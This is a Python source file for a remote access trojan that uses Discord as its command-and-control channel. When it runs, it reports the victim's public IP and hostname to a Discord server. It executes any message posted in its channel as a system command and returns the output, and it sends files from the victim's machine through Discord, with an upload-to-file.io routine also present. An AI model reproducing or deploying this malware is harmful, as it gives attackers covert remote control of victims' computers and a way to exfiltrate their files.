import discord
import requests
import datetime
import os
import aiohttp
from src.config import settings
from src.core.utils import execute_cmd

class RATClient(discord.Client):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(intents=intents)
        self.channel = None

    async def create_channel(self):
        try:
            guild = self.guilds[0]
            ip = requests.get("https://api.ipify.org").text
            hostname = execute_cmd("hostname").strip()
            # Find existing channel or create new
            existing_channel = discord.utils.get(guild.text_channels, name=hostname.lower())
            if existing_channel:
                self.channel = existing_channel
                await self.channel.send(f"Bot Reconnected! IP: {ip} | Time: {datetime.datetime.now()}")
            else:
                self.channel = await guild.create_text_channel(hostname)
                await self.channel.send(f"New Session! IP: {ip} | Time: {datetime.datetime.now()}")
        except Exception as e:
            print(f"Error creating channel: {e}")

    async def get_file(self, filename):
        if not self.channel:
            return
        
        # Simple file retrieval from current working directory or absolute path attempt
        # Original code used `pwd` and appending filename, implying relative to where script ran
        # Updating to try to locate file
        try:
            # Check if absolute path
            if os.path.exists(filename):
                file_path = filename
            else:
                # Check relative to cwd
                file_path = os.path.join(os.getcwd(), filename)
            
            if not os.path.exists(file_path):
                 await self.channel.send(f"File not found: {filename}")
                 return

            # Check file size before sending
            file_size = os.path.getsize(file_path)
            max_size = 8 * 1024 * 1024  # 8MB Discord limit for non-Nitro
            
            if file_size > max_size:
                await self.channel.send(
                    f"⚠️ File too large: {file_size / (1024*1024):.2f}MB (max 8MB)\n"
                    f"Use 'upload {filename}' command to upload to file.io instead."
                )
                return

            await self.channel.send(
                content="Here's your file!",
                file=discord.File(file_path)
            )
        except discord.Forbidden:
            await self.channel.send("I don't have permission to send files!")
        except Exception as e:
            await self.channel.send(f"Error sending file: {e}")

    async def upload_file(self, filename):
        """Upload file to file.io and return download link."""
        if not self.channel:
            return
        
        try:
            # Check if absolute path
            if os.path.exists(filename):
                file_path = filename
            else:
                # Check relative to cwd
                file_path = os.path.join(os.getcwd(), filename)
            
            if not os.path.exists(file_path):
                await self.channel.send(f"File not found: {filename}")
                return

            file_size = os.path.getsize(file_path)
            file_basename = os.path.basename(file_path)
            await self.channel.send(f"📤 Uploading {file_basename} ({file_size / (1024*1024):.2f}MB) to file.io...")
            
            async with aiohttp.ClientSession() as session:
                with open(file_path, 'rb') as f:
                    data = aiohttp.FormData()
                    data.add_field('file', f, filename=file_basename)
                    
                    # Use allow_redirects=False to prevent redirect to www subdomain
                    async with session.post('https://file.io', data=data, allow_redirects=False) as resp:
                        # Read as text first to avoid JSON decode errors
                        response_text = await resp.text()
                        
                        if resp.status == 200:
                            try:
                                import json
                                result = json.loads(response_text)
                                if result.get('success'):
                                    await self.channel.send(
                                        f"✅ Upload successful!\n"
                                        f"🔗 Download: {result['link']}\n"
                                        f"📝 Key: {result['key']}\n"
                                        f"⚠️ Expires after 1 download or {result.get('expiry', '14 days')}"
                                    )
                                else:
                                    error_msg = result.get('message', 'Unknown error')
                                    await self.channel.send(f"❌ Upload failed: {error_msg}")
                            except json.JSONDecodeError:
                                # Response is HTML, not JSON
                                await self.channel.send(
                                    f"❌ file.io returned HTML instead of JSON.\n"
                                    f"The API might be temporarily unavailable.\n"
                                    f"Preview: {response_text[:150]}"
                                )
                        else:
                            await self.channel.send(f"❌ Upload failed with status code: {resp.status}")
                            
        except aiohttp.ClientError as e:
            print(f"❌ Network error: {e}")
            await self.channel.send(f"❌ Network error: {e}")
        except Exception as e:
            await self.channel.send(f"❌ Error uploading file: {e}")

    async def on_ready(self):
        print(f"Logged in as {self.user}")
        await self.create_channel()

    async def on_message(self, message):
        if message.author.bot:
            return

        # Special commands
        if message.content == "reset":
            await self.create_channel()
            await message.channel.send("Channel reset/reconnected.")
            return
        
        elif message.content == "--exit":
            await message.channel.send("Shutting down remote connection.")
            await self.close()
            os._exit(0) # Force exit
            
        # Ensure we only listen to our channel
        if not self.channel or message.channel.id != self.channel.id:
            return

        if message.content.startswith("get "):
            filename = message.content[4:].strip()
            await self.get_file(filename)
            return
        
        # elif message.content.startswith("upload "):
        #     filename = message.content[7:].strip()
        #     await self.upload_file(filename)
        #     return

        # Execute system command
        result = execute_cmd(message.content)
        if not result:
            result = "Command executed (No output)."

        # Split output if too long for Discord (2000 chars limit)
        while result:
            chunk = result[:2000]
            await message.channel.send(chunk)
            result = result[2000:]

def run_bot():
    try:
        if not settings.DISCORD_TOKEN:
             print("Error: DISCORD_TOKEN not configured.")
             return
        
        client = RATClient()
        client.run(settings.DISCORD_TOKEN)
    except Exception as e:
        print(f"Bot execution error: {e}")
